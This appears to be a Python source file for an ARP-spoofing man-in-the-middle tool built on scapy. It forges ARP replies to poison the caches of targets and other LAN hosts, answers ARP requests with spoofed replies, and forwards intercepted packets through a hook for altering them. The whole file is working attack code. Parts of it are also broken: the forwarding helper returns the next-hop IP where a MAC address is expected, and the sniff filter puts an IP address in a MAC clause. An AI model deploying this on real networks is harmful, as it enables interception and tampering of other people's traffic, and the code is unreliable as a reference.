from scapy import all as scapy
from scapy.interfaces import NetworkInterface
from scapy.packet import Packet
from scapy.route import Route

from network_entity.ARPCachingNetworkEntity import ARPCachingNetworkEntity
from common.filters import ARP_REQUEST_BPF
from common.types import IPAddress, ARPCache, MACAddress


class Spoofer(ARPCachingNetworkEntity):

    def __init__(self, interface: NetworkInterface = None, route: Route = None):
        super(Spoofer, self).__init__(interface=interface, route=route)

        self._targets: ARPCache = {}

    @property
    def arp_request_bpf(self) -> str:
        target_mac_bpf = " or ".join((f"ether host {self._query_arp_cache(ip)}" for ip in self._targets))
        return f"arp and {ARP_REQUEST_BPF} and ({target_mac_bpf}) and not ether src {self.ip}"

    def add_target(self, target_ip: IPAddress):
        self._targets[target_ip] = self._query_arp_cache(target_ip)

    def spoof_responsive(self, timeout: int = None):
        """Actively listen to arp requests and send misleading responses."""
        scapy.sniff(filter=self.arp_request_bpf,
                    prn=self.__handle_arp_requests,
                    timeout=timeout)

    def spoof_once(self):
        """Spoof all connections of every spoofing target."""
        packets = []
        for target in self._targets:
            for lan_entity in self.lan_entities:
                if target != lan_entity and self.ip != lan_entity:
                    packets.append(self._build_spoofing_packet(spoofed_ip=target,
                                                               target_ip=lan_entity))
                    packets.append(self._build_spoofing_packet(spoofed_ip=lan_entity,
                                                               target_ip=target))
        scapy.sendp(packets,
                    iface=self.interface,
                    count=2)

    def _build_spoofing_packet(self, spoofed_ip: IPAddress, target_ip: IPAddress,
                               target_mac: MACAddress = None) -> scapy.packet.Packet:
        target_mac = target_mac or self._query_arp_cache(target_ip)
        return scapy.Ether(
            dst=target_mac,
            src=self.mac
        ) / scapy.ARP(
            op="is-at",
            psrc=spoofed_ip,
            pdst=target_ip,
            hwsrc=self.mac,
            hwdst=target_mac
        )

    def __get_forward_destination_mac(self, received_packet: Packet) -> MACAddress:
        """Get the intended MAC destination of a packet to forward."""
        next_hop = self.get_next_hop(received_packet.getlayer('IP').dst)
        if next_hop == self.gateway:
            dst_mac = self._query_arp_cache(self.gateway)
        elif next_hop == "0.0.0.0":
            dst_mac = self._query_arp_cache(received_packet.getlayer('IP').dst)
        else:
            dst_mac = self._query_arp_cache(next_hop)

        return next_hop

    def __handle_misdirected_packet(self, received_packet: Packet):
        """Forward a packet destined to its true destination."""
        forwarded_packet = received_packet.copy()
        forwarded_packet.getlayer('Ether').src = self.mac
        forwarded_packet.getlayer('Ether').dst = self.__get_forward_destination_mac(received_packet)

        # Apply changes if needed.
        for mangler in self._mangle_filters:
            forwarded_packet = mangler(forwarded_packet) or forwarded_packet

        scapy.sendp(forwarded_packet, iface=self.interface)

    def __handle_arp_requests(self, recieved_packet: Packet):
        response = self._build_spoofing_packet(spoofed_ip=recieved_packet.getlayer("ARP").pdst,
                                               target_ip=recieved_packet.getlayer("ARP").psrc,
                                               target_mac=recieved_packet.getlayer("ARP").hwsrc)
        scapy.sendp(response, iface=self.interface, count=2)

    @property
    def _mangle_filters(self):
        """A list of functions that gets Packet and return Packet."""
        return []
